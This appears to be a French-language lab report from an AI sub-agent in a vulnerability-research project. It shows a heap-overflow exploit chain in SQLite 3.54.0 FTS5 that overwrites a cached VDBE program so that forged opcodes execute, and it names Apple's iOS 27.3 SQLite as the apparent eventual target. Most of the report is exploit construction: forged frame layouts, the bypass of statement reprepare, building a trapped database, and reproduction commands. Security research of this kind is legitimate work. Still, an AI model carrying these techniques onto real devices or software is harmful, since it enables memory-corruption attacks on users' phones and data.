# issue4-gen — Issue 4 généralisée du 01/12/2026 : construction d'une trame en base et **exécution d'un programme VDBE forgé** dans le `pIdxSelect` en cache (labo 3.54.0, XZone simulé) ; condition nouvelle : `aVar[0]` forgé = `{u.i=1, flags=MEM_Int}` pour éviter le reprepare

Sous-agent « issue4-gen », vague 31, 2026-12-31. Périmètre : `Nobreak/agents/issue4-gen/` et
scratch `/tmp/issue4-gen/`. Aucun autre fichier du dépôt modifié, aucun commit/push,
**aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux x86_64 + statique seulement).

Statut : **laboratoire Linux x86_64**, SQLite 3.54.0 (source du fork Apple 27.3 ; contrôle 3.55.0),
allocateur **XZone simulé** (`tools/xz_sim.c`, copie de `agents/aop-0112`), binaire `-no-pie`.
Rien n'est exécuté sur iPhone ; pas de source Apple ; pas d'exploit arm64e.

---

## 0. Réponse courte

| # | Question de la mission | Réponse | Statut |
| --- | --- | --- | --- |
| 1 | Construire une base FTS5 à assez de colonnes pour que l'Issue 4 généralisée écrive un motif choisi (programme VDBE) dans le `aOp` du `pIdxSelect` en cache, avec un `aVar` sain dans la même trame | **Fait** : table `ft` à **128 colonnes** (`detail=column`), requête `MATCH '{c0 c2 c3 … c124} : apple'` (colset = 120 colonnes, **c1 exclue**) ; poslist d'entrée de **792 o** (bloc forgé 807 o) dont le callback `fts5PoslistOffsetsCallback` émet **S = 2024 o** : 1024 o remplissent le tampon `out` (bloc XZone 1024), les **1000 o suivants** écrasent le bloc voisin = `aOp` vivant du `pIdxSelect` (`req=1000`, 25 slots de 40 o). Trame T (S[1024..2024)) : slots 0..2 = `OP_Integer(p1=2,p2=1)`, `OP_ResultRow(p1=1,p2=1)`, `OP_Halt(p1=0)` ; slots 3..17 = remplissage `[05 ff×9]` (`p4type=0xFF` = `P4_STATIC`, jamais libéré) ; `apCsr[0..2]=0` ; `aVar[0]` = Mem `{u.i=1 (segid), flags=MEM_Int (0x0004), szMalloc=0, db=0x600000000000}` ; `aVar[1]` = Mem `{flags=0, szMalloc=0, db=0x600000000000}`. | **Mesuré** (`logs/int2_sim.txt`, `tools/analyze.py`) |
| 2 | Forcer le `sqlite3_step` du `pIdxSelect` corrompu (2e `MATCH`) et voir si le programme forgé s'exécute | **OUI, il s'exécute** — après avoir franchi **deux obstacles** nouveaux : (a) le 1er `seek` déclenche un **reprepare automatique** (`p->expired` : `expmask` bit 0 = paramètre `segid=?`, `sqlite3_bind_int64(1,1)` voit `aVar[0]` non-`MEM_Int` → `expired=1` → `sqlite3Reprepare` ; l'ancien `aOp` est libéré, le nouveau est alloué juste après → le tampon `out` réutilise le bloc libéré et le débordement tombe sur le `aOp` vivant) ; (b) au 2e `seek`, le bind `sqlite3_bind_int64(pIdxSelect,1,1)` **n'expire pas** si `aVar[0]` forgé est `MEM_Int` de valeur **1 = `pSeg->iSegid`** (`sqlite3_bind_int64` ne périme que si la valeur change ; le bit `expmask` du paramètre 2 est absent) → `expired=0`, **pas de reprepare** → `sqlite3VdbeExec` sur le `aOp` écrasé → `NBOP slot=0 op=72 (OP_Integer) p1=2 p2=1`, `NBOP slot=1 op=85 (OP_ResultRow) p1=1 p2=1` → `sqlite3_step` rend **SQLITE_ROW (rc=100)** avec **val=2** → `iPg=1, bDlidx=0` ; `VACUUM main INTO` **rc=0**, aucun SIGSEGV ; table `pwn` compactée = **3 lignes** (`1,1,1`). | **Mesuré** (`logs/int2_sim.txt` lignes 89–113) |
| 3 | Contrôles | **p1=4** : `NBOP p1=4` → `step rc=100 val=4 iPg=2` → 2e bras sans ligne (page feuille 2 inexistante) → `pwn` = **2 lignes** (effet SQL visible). **Halt** (slot 0 = `OP_Halt p1=0`) : `step rc=101` (`SQLITE_DONE`), `iPg` reste 1 → `pwn` = 3 lignes. **Naïf** (`aVar[0]` tout zéro) : 2e `seek` `expired=1` → `NBEXP` → reprepare → **0 opcode forgé exécuté** (`NBOP=0`), `step rc=101`, `pwn` = 3 lignes. **3.55.0** : `VACUUM` rejeté (`fts5: corruption in table "ft"`, rc=1). **Build sans `-DNDEBUG`** (assertions actives) : mêmes opcodes exécutés, aucune assertion, rc=0. | **Mesuré** (`logs/int4_sim.txt`, `halt_sim.txt`, `naive_sim.txt`, `int2_assert_sim.txt`) |
| 4 | 27.3 est-il concerné ? | Selon les preuves statiques existantes (`agents/report-1102`, `batch-0112`, `aop-0112`) : oui, le bug Issue 4 (`fts5PoslistOffsetsCallback`, `0x19e905abc`) est présent dans le `libsqlite3.dylib` 27.3 (fork 3.53.0-ère, correctifs du 02/12 2026 absents). **Non re-désassemblé ici.** Limites pour 27.3 : il faut (a) une adresse lisible connue pour `aVar[0].db` (ici un `mmap` fixe `0x600000000000` du harnais ; sur iPhone aucune fuite de ce type n'existe aujourd'hui), (b) la géométrie XZone réelle de BackupAgent2 (non testée, `d367d03`). | **Fait statique antérieur + hypothèse** |
| 5 | Verdict | La voie « Issue 4 généralisée → opcodes VDBE forgés exécutés par `sqlite3_step` » **n'est plus théorique** : elle est démontrée de bout en bout au labo (trame construite en base, 2e `MATCH`, `Integer`+`ResultRow` puis `Halt`, valeur et nombre de lignes SQL pilotés). Ce n'est pas encore un appel de fonction ni une écriture : programme limité aux opcodes 0x00..0x7f sans pointeur `p4` ; l'obstacle « adresse de `aVar.db` » et la transposition 27.3 restent ouverts. | — |

---

## 1. Méthode et builds

- **Amalgames** `/tmp/nb-sq/sqlite-amalgamation-3540000` (3.54.0 = source du fork Apple) et `-3550000`
  (corrigé, contrôle). Options proches d'Apple (FTS3/4/5, RTREE, DBSTAT, BYTECODE, DQS=3,
  MAX_PAGE_SIZE=65536, THREADSAFE=0, STMT_SCANSTATUS, `-O1 -g`).
- `build.sh` → `/tmp/issue4-gen/` :
  - `sq354`, `sq355` : CLI 3.54.0 / 3.55.0 ;
  - `sim_i4` : driver `tools/sim_i4.c` (copie de `aop-0112`/`sim_vac.c` + `mmap` fixe
    `0x600000000000` pour `nb_fake_db` + impression des lignes en mode `query`) + amalgame 3.54.0
    patché par `tools/patch_trace.py`, `patch_sim_xz.py` (XZone simulé), `patch_xz_extra.py`
    (`nb_report_overflow` en fin de `fts5SegiterPoslist`), **`dbg_patch.py`** (NBREADY, NBEXEC,
    NBWATCH/NBOP par opcode, NBCLEAR, NBSEEK, NBBIND, NBVAR, NBEXP), **`-DNDEBUG -no-pie`** ;
  - `sim_i4_assert` : même source **sans `-DNDEBUG`** (assertions actives).
- **Tools** : `tools/model.py` (émulateur exact du callback, marche des varints, construction de
  l'entrée inverse, `design()`), `tools/gen.py` (base + base piégée `_vac.db` avec la ligne
  `sqlite_schema` forgée `CREATE TABLE IF NOT EXISTS pwn AS <SELECT>`), `tools/analyze.py`
  (84 vérifications).
- **Rejeu** : `sh run_all.sh` → **exit 0, 84 « ok », 0 FAIL** (`logs/run_all.txt`).

---

## 2. Modèle : écrire S (2024 o) avec l'Issue 4 généralisée

Rappel (vague 30) : avec `detail=column`, `fts5PoslistOffsetsCallback` (3.54.0) transforme chaque
varint d'entrée `v` en `iRead = iRead + v - 2` ; s'il est dans le colset `C`, il émet
`putvarint(iRead + 2 - iWrite)`. Le flux émis S est donc une suite de varints de deltas `d_k` qui
font marcher `w_k = w_{k-1} + d_k - 2` (départ `w_{-1}=0`), avec tous les `w_k ∈ C ⊆ [0, nCol-1]`.

**Deux leviers d'amplification** (sortie > entrée pour tenir dans `nSpace=1024` avec `|S|=2024`) :
- un varint de sortie **9 o** `ff×8 ff` = delta `-1` : la marche descend de **3** (de `L+3` à `L`) ;
- il s'obtient avec **2 octets d'entrée** `[00, 01]` (descente invisible par `L+1 ∉ C`, puis
  atterrissage `v=1`), contre 9 o en direct → **gain +7 o** par varint de 9 o ;
- les autres varints (1 o `0x00..0x7F`, ou davantage) coûtent leur taille.

**Motif de base** : cycle de 10 o `[05, ff×8 ff]` = `0 → 3 → 0` (coût 3 o en entrée), à condition
que **1 ∉ C** (valeur invisible). Les octets fixes de la trame (en-tête des opcodes, `aVar`)
traversent la marche ; tous les `w_k` visités forment `C`.

### 2.1 Trame S (2024 o) — `tools/model.py:design()`

| Région de S | Offsets | Contenu |
| --- | --- | --- |
| `P` | 0..1023 | 102 cycles `[05 ff×8 ff]` (1020 o) + 3 octets `0x02` (marche fixe) + saut `0x09` vers `a=7` |
| `A` (trame `aOp`) | 1024..1143 | 3 slots `VdbeOp` forgés : `OP_Integer p1=2 p2=1` (0x48), `OP_ResultRow p1=1 p2=1` (0x55), `OP_Halt p1=0 p2=0` (0x47) — 120 o |
| `B` | 1144..1887 | 74 cycles `[05 ff×8 ff]` + 3 `0x02` + saut `0x7C` vers `v0=124` (variante `p1=4` : 1 octet `0x00` en tête pour redescendre de 2 à 0) |
| `T` (queue `aOp`) | 1888..2023 | `apCsr[0..2]=0` (24 o) ; `aVar[0]` : `u.i=1`, `z=0`, `n=0`, `flags=0x0004` (`MEM_Int`), `enc=0`, `eSubtype=0`, `db=0x600000000000`, `szMalloc=0`, `uTemp=0`, `zMalloc=0`, `xDel=0` ; `aVar[1]` : idem sans `u.i`/`flags` (tout 0 sauf `db`) |

- Offsets dans le bloc `aOp` (1000 o utiles sur 1024) : slots 0..17 = 720 o ; `apCsr` à 864..887 ;
  `aVar[0]` à 888..943 ; `aVar[1]` à 944..999 (même disposition Apple/3.54.0 que `aop-0112`).
- **Marche** : `S` = 616 varints dont **176 varints de 9 o** ; `w` reste dans **0..124** (fin 49) ;
  `C` = **120 colonnes** (max `c124`), **1 ∉ C** ; `nCol = 128` (> 100 → `fts5IterSetOutputs_Col`,
  le chemin vulnérable, et pas `Col100`).
- **Entrée** : `build_input()` produit **792 o** ≤ 1016 → `nSpace = 1024` ; `simulate()` (copie
  exacte du callback) rend exactement `S`.
- **Pointeur `db`** : `0x600000000000` (mappé fixe par `sim_i4.c` via `mmap(MAP_FIXED_NOREPLACE)`,
  zone zéro de 128 Kio) → ses 8 octets little-endian `00 00 00 00 00 60 00 00` sont **tous < 0x80**
  (varints 1 o dans le flux). `pnBytesFreed` à `+0x320` vaut 0 → `releaseMemArray` final ne
  déréférence rien d'autre et ne libère rien (`flags` sans `MEM_Dyn`, `szMalloc=0`).
- **Sûreté à la finalisation** : `vdbeFreeOpArray` (18 slots) n'appelle `freeP4` que si
  `p4type <= P4_FREE_IF_LE (-7)` ; slots 0..2 : `p4type=0` (`P4_NOTUSED`) ; slots 3..17 :
  `p4type=0xFF` = `-1` (`P4_STATIC`, non libéré) — et dans la variante `p1=4`, `p4type=5`.
  Vérifié pour les 4 trames (`analyze.py`). `closeAllCursors` lit `apCsr[0..2]=0` → rien.

### 2.2 Base forgée (`tools/gen.py`)

- `CREATE VIRTUAL TABLE ft USING fts5(c0, …, c127, detail=column)` ; `INSERT` d'une ligne
  `'apple'` ×128 ; `UPDATE ft_data SET block = <feuille 807 o> WHERE id = 137438953473`
  (`FTS5_SEGMENT_ROWID(segid=1, pgno=1)`).
- Feuille forgée : `szLeaf=806` (0x326), terme `06 30 "apple"` (`FTS5_MAIN_PREFIX` 0x30 + apple),
  delta rowid `01`, `nPos*2 = 1584` (`8c 30`), **poslist d'entrée 792 o**, pgidx `04`.
- Base piégée `*_vac.db` (méthode `aop-0112`) : copie + vue `pwn` + ligne `sqlite_schema`
  `type='table' name='pwn' rootpage=2 sql='CREATE TABLE IF NOT EXISTS pwn AS <SELECT>'` avec
  `<SELECT>` = `SELECT rowid FROM ft WHERE ft MATCH '{…120 colonnes…} : apple' UNION ALL` + même
  bras (2 `MATCH`).
- Note sur la lecture du résultat : la base compactée a un schéma `pwn` en double (table créée +
  vue copiée) ; elle se lit avec `.dbconfig defensive off` + `.dbconfig writable_schema on`
  (comme `agents/aop-0112`). La table `pwn` reçoit les lignes du `CREATE TABLE AS` **plus** une
  ligne de la copie `INSERT INTO vacuum_db.pwn SELECT * FROM main.pwn` (la vue `SELECT 1 AS z`).

---

## 3. Ce qui se passe à l'exécution (faits mesurés)

### 3.1 1er `seek` : reprepare automatique, puis débordement sur le `aOp` vivant

```text
89:  NBSEEK pre  … vdbe=0x…5600 aOp=0x…d800 aVar=0x…db78 nOp=18 nOpAlloc=25 … expmask=1 smimask=0 expired=1
90:  NBEXP p=0x…5600 aOp=0x…d800 zSql=SELECT pgno FROM 'main'.'ft_idx' WHERE segid=? AND term<=? ORDER BY term DESC LIMIT 1
94:  NBEXEC no=43 p=0x…5600 aOp=0x…dc00 … nOp=18 … (statement re-préparé, propre)
95:  NBSEEK post … rc=100 val=2 iPg=1 bDlidx=0
99:  XZOVERFLOW rowid=1 out.p=0x…d800 out.n=1024 nSpace=1024 block=1024 zone=tiny chunk=23 bidx=2 len=1000 write_end=2024 beyond_block=1000
      src_head=4800000002000000010000000000000000000000000000000000000000000000
100: XZREPORT tag=overflow ptr=0x…d800 req=1024 block=1024 … block_end=0x…dc00
101: XZREPORT next seq=3627 alive=1 ptr=0x…dc00 req=1000 block=1024 zone=tiny chunk=23 bidx=3 delta=1024
      head=4800000002000000010000000000000000000000000000000000000000000000
```

- **Pourquoi le reprepare** : `expmask=1` (bit 0 = paramètre 1, `segid=?`, posé par
  `sqlite3VdbeReprepareOnBind` ← `exprCompareVariable` ← `whereLoopOutputAdjust` ←
  `whereLoopAddBtree`, `NBVAR iVar=1`). `sqlite3_bind_int64(pIdxSelect, 1, 1)` sur un `aVar[0]`
  vierge (`flags=MEM_Null`) voit une valeur qui change → `p->expired=1` → `sqlite3_step` renvoie
  `SQLITE_SCHEMA` → `sqlite3Reprepare` (swap + `sqlite3Finalize` de l'ancien Vdbe).
- **Géométrie** : l'ancien `aOp` (`0x…d800`, 1024 o) est libéré pendant ce reprepare ; le nouveau
  (`0x…dc00`) est attribué dans le même chunk juste après ; le tampon `out` (1024 o, alloué par
  `fts5BufferGrow` pendant `xSetOutputs`) réutilise le bloc libéré → **son voisin immédiat est le
  `aOp` vivant du `pIdxSelect`** (`req=1000`, tête déjà = notre slot 0).
- Le débordement écrit **1000 o** (S[1024..2024)) : tout le bloc `aOp` sauf 24 o de marge.

### 3.2 2e `seek` : plus de reprepare, opcodes forgés exécutés

```text
108: NBSEEK pre … vdbe=0x…5600 aOp=0x…dc00 aVar=0x…df78 nOp=18 nOpAlloc=25 … expmask=1 smimask=1 expired=0
109: NBEXEC no=45 p=0x…5600 aOp=0x…dc00 nOp=18 nOpAlloc=25 pc=0 … zSql=SELECT pgno FROM 'main'.'ft_idx' WHERE segid=? …
111: NBOP n=1 aOp=0x…dc00 slot=0 op=72 p4t=0 p5=0 p1=2 p2=1 p3=0
112: NBOP n=2 aOp=0x…dc00 slot=1 op=85 p4t=0 p5=0 p1=1 p2=1 p3=0
113: NBSEEK post … rc=100 val=2 iPg=1 bDlidx=0
```

- `aVar[0]` forgé : `u.i=1`, `flags=MEM_Int` ; `sqlite3_bind_int64(pIdxSelect,1,1)` :
  - `smimask=0` : `(pVar->flags & MEM_Int)==0 || pVar->u.i != iValue` → **faux** → pas d'expiration ;
  - `smimask=1` (cas du Vdbe re-préparé) : `sm1` (`MEM_Int` et 0..1) == `sm2` (1 ∈ 0..1) → **pas
    d'expiration**.
  `sqlite3_bind_blob(2, …)` : `vdbeUnbind` teste le bit 1 de `expmask=1` → absent → pas
  d'expiration non plus (et libère `aVar[1]` forgé sans effet). **`expired=0`**.
- `sqlite3_step` → `pc=0`, `VDBE_RUN_STATE`, `sqlite3VdbeExec` sur le bloc `0x…dc00` :
  `OP_Integer` (slot 0) écrit `aMem[1] = 2` ; `OP_ResultRow` (slot 1) met
  `pResultRow = &aMem[1]`, `p->pc=2`, renvoie **`SQLITE_ROW`** ; `fts5SegIterSeekInit` lit
  `sqlite3_column_int(pIdxSelect, 0)` = **2** → `iPg=1, bDlidx=0` (même comportement que la
  valeur réelle).
- Ensuite `sqlite3_reset` → `sqlite3VdbeHalt` : `closeAllCursors` voit `apCsr[0..2]=0`,
  `releaseMemArray(aMem…)` (allocation séparée, intacte) ; `sqlite3VdbeRewind` → READY ;
  `sqlite3_bind_null(pIdxSelect, 2)` → libère `aVar[1]` (`MEM_Blob|MEM_Static`, `szMalloc=0`) →
  `MEM_Null`. La requête continue, la 2e `MATCH` refait un débordement dans un bloc **frais**
  (bidx=4, voisin bidx=5 « fresh ») sans effet, puis `VACUUM` se termine **rc=0**.
- Finalisation du `pIdxSelect` en fin de connexion : `NBCLEAR … aVar0db=0x600000000000` ;
  `releaseMemArray(aVar,2)` : `db->pnBytesFreed` (zone zéro) = 0, `flags` non dynamiques,
  `szMalloc=0` → rien ; `vdbeFreeOpArray` : aucun `freeP4` (cf. §2.1) ; pas de crash.

### 3.3 Variantes et contrôles

| Cas | Programme forgé (slot 0..) | 2e `step` | `pwn` (base compactée) | `VACUUM` | Log |
| --- | --- | --- | --- | --- | --- |
| `int2` | `Integer p1=2 p2=1` ; `ResultRow p1=1 p2=1` ; `Halt` | rc=100 **val=2**, `iPg=1` | **3** lignes (`1,1,1`) | rc=0 | `logs/int2_sim.txt` |
| `int4` | idem avec `p1=4` | rc=100 **val=4**, `iPg=2` | **2** lignes (`1,1`) | rc=0 | `logs/int4_sim.txt` |
| `halt` | `Halt p1=0 p2=0` ; slots 1..2 = 8 cycles | rc=101 (`DONE`), `iPg=1` | **3** lignes | rc=0 | `logs/halt_sim.txt` |
| `naive` | `Integer/ResultRow/Halt` mais `aVar[0]` tout zéro | `expired=1` → reprepare → rc=101 ; **NBOP=0** | 3 lignes | rc=0 | `logs/naive_sim.txt` |
| `int2` (assert) | idem `int2`, binaire sans `-DNDEBUG` | rc=100 val=2 ; NBOP 72 puis 85 | 3 | rc=0 | `logs/int2_assert_sim.txt` |
| contrôle 3.55.0 | — | — | — | **rejeté** `fts5: corruption in table "ft"` rc=1 | `logs/run_all.txt` |

- `int4` : `iPg=2` → `fts5SegIterNextPage` cherche `FTS5_SEGMENT_ROWID(1,2)` (absent de
  `ft_data`) → le 2e bras ne rend aucune ligne → la table `pwn` perd une ligne. C'est un **effet
  SQL visible** de la valeur choisie par le programme forgé (3 → 2 lignes).
- `halt` : `OP_Halt p1=0` → `sqlite3VdbeHalt` → `SQLITE_DONE` ; `iPg` reste à sa valeur initiale 1
  → même résultat que la valeur réelle (3 lignes).
- `naive` : si `aVar[0].flags` n'est pas `MEM_Int` (ou `u.i != 1`), `sqlite3_bind_int64` périme le
  statement (`expired=1`) → `sqlite3Reprepare` remplace le `aOp` par un programme propre (NBEXP
  ×2) et finalise l'ancien (sans crash grâce au `aVar` sain) → **aucun opcode forgé exécuté**.
  C'est le piège que la vague 30 ne pouvait pas voir (elle s'arrêtait au crash du bind).
- Build avec `assert()` actives : aucune assertion déclenchée dans ce chemin (les champs forgés
  sont cohérents : `p2=1 ≤ nMem+1-nCursor`, `nResColumn==p2==1`, `p1+p2` dans les bornes, `p4type`
  valides).

---

## 4. Faits / hypothèses / échecs / limites

**Faits (mesurés, labo Linux x86_64, SQLite 3.54.0, XZone simulé, `-DNDEBUG`)**
- Trame S (2024 o) construite en base (128 colonnes, colset de 120, poslist 792 o) ; émulation
  exacte du callback (`simulate == S`) ; `XZOVERFLOW` 1000 o exactement sur le `aOp` `req=1000`
  du `pIdxSelect` (`logs/int2_sim.txt`).
- 1er `seek` : reprepare (`NBEXP`) dû à `expired=1` (bind de `segid=?`, `expmask=1`) ; l'ancien
  `aOp` libéré est réutilisé par `out` ; le nouveau `aOp` est le voisin écrasé.
- 2e `seek` : `expired=0` grâce à `aVar[0] = {u.i=1, flags=MEM_Int}` ; `NBEXEC` sur le bloc
  écrasé ; `NBOP` `OP_Integer` (72) puis `OP_ResultRow` (85) ; `step` rc=100 val=2 ; `VACUUM`
  rc=0 ; `pwn` 3 lignes.
- Variantes : `p1=4` → val=4, iPg=2, `pwn` 2 lignes ; `Halt` → rc=101 ; `naive` → reprepare,
  0 opcode forgé ; 3.55.0 → `fts5: corruption in table "ft"` ; build sans `-DNDEBUG` → OK.
- 84 vérifications `run_all.sh` exit 0 (`logs/run_all.txt`).

**Hypothèses (non vérifiées)**
- Disposition Apple 27.3 identique à 3.54.0 (`VdbeOp` 40 o, `aVar` en queue du `aOp`, `Mem` 56 o,
  `apCsr` à +864) : héritée de `fce5-aop`/`aop-0112` ; non re-vérifiée dans le dylib ici.
- Le planificateur 27.3 (fork 3.53.0-ère) pose bien `expmask` bit 0 pour `segid=?` et
  `sqlite3_bind_int64` a la même logique « n'expire que si la valeur change » : non vérifié sur
  le dylib (le code 3.53.0 n'a pas été recompilé ici ; à confirmer par désassemblage).
- La géométrie XZone réelle de BackupAgent2 (mono-thread simulé ici, tas réel inconnu) : le
  voisinage `out` → `aOp` du `pIdxSelect` dépend de l'ordre exact des allocations du VACUUM.
- Une adresse lisible pour `aVar[0].db` sur 27.3 : le harnais la fournit (`mmap` fixe
  `0x600000000000`) ; aucune fuite actuelle ne donne une adresse valide exploitable sur 27.3.
- Le même mécanisme peut viser d'autres opcodes 0x00..0x7f (ex. `OP_Goto`, `OP_String` avec
  `p4` statique, `OP_SetCookie` avec `nCol` plus grand) : le modèle le permet, non construit ici.

**Échecs / pièges**
- Premier montage (vague 30, trame `aVar` à zéro) : au 2e `seek`, le bind périme le statement et
  `sqlite3_step` re-prépare → le `aOp` écrasé n'est **jamais** exécuté (`logs/naive_sim.txt`).
  C'est ce qui a motivé `aVar[0] = {u.i=segid, flags=MEM_Int}`.
- Premier jet du design avec `p1=4` : la marche du programme finit à `w=2` et le cycle `[05
  ff×9]` exige un atterrissage `5→2` impossible (les valeurs 3 et 4 sont dans le colset) ;
  corrigé par un octet `0x00` de tête de `B` (redescend 2→0) et un remplissage ajusté.
- `aVar[0]` en `u.i=1` : si le segment FTS5 n'avait pas `segid=1`, il faudrait la valeur réelle
  (dérivée de l'id de la feuille : `id >> 37`).
- `p4` des slots de remplissage : un remplissage naïf (octets `ff` avec `p4type` ≤ -7) aurait
  déclenché `freeP4` sur un pointeur bidon à la finalisation ; ici `p4type=-1` (`P4_STATIC`).

**Limites**
- Pas de test iPhone (`d367d03`) ; pas de source Apple ; pas de re-vérification statique du
  layout 27.3 dans ce sous-agent.
- Programme forgé limité à des opcodes sans pointeur : aucune écriture mémoire, aucun appel de
  fonction ; la valeur `val=4` ne fait que piloter le numéro de page FTS5 (`iPg`).
- Le pointeur `db` (et tout autre pointeur) doit être connu à l'avance ; dépend de l'ASLR réelle.
- Géométrie XZone simulée (un thread, sans magazines) ; les tailles/voisinages réels peuvent
  différer.
- `out.db` a un schéma `pwn` en double (table + vue) : lecture avec `writable_schema on`.

---

## 5. Reproduction et fichiers

```sh
cd Nobreak/agents/issue4-gen
sh run_all.sh          # build + analyse, exit 0 (84 ok) -> logs/run_all.txt
# détail d'un cas :
python3 tools/gen.py /tmp/issue4-gen/x.db /tmp/issue4-gen/sq354 128 2 --twice
NB_DBG=1 NB_REPORT=1 NB_WATCH=1 /tmp/issue4-gen/sim_i4 run /tmp/issue4-gen/x.db_vac.db /tmp/issue4-gen/o.db
printf '.dbconfig defensive off\n.dbconfig writable_schema on\nSELECT count(*) FROM pwn;\n' \
  | /tmp/issue4-gen/sq354 /tmp/issue4-gen/o.db
```

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `build.sh` | builds `sq354`, `sq355`, `sim_i4` (`-DNDEBUG`), `sim_i4_assert` |
| `run_all.sh` | rejeu complet (exit 0, 84 ok) |
| `dbg_patch.py` | instrumente 3.54.0 : NBREADY, NBEXEC, NBWATCH/NBOP, NBCLEAR, NBSEEK, NBBIND, NBVAR, NBEXP |
| `tools/model.py` | modèle du callback, marche des varints, construction inverse, trame S (int/halt/naive) |
| `tools/gen.py` | base forgée + base piégée `_vac.db` (`UNION ALL` de 2 `MATCH`) |
| `tools/analyze.py` | 84 vérifications (modèle, 4 cas + assert + contrôle 3.55.0) |
| `tools/sim_i4.c` | driver READONLY + `VACUUM main INTO` + XZone + `mmap` fixe `0x600000000000` |
| `tools/xz_sim.c`, `xz_sim.h`, `patch_trace.py`, `patch_sim_xz.py`, `patch_xz_extra.py`, `framing.py` | copies de `agents/aop-0112/tools/` (non modifiées à la source ; `xz_sim.h` + `#include <execinfo.h>`) |
| `logs/run_all.txt` | sortie du rejeu (84 ok) |
| `logs/int2_sim.txt`, `int4_sim.txt`, `halt_sim.txt`, `naive_sim.txt`, `int2_assert_sim.txt` | logs filtrés (sans le bruit `[T4] cb`) des 5 exécutions |

Non versionné (`/tmp/issue4-gen/`) : binaires, amalgames copiés, bases, sorties complètes.
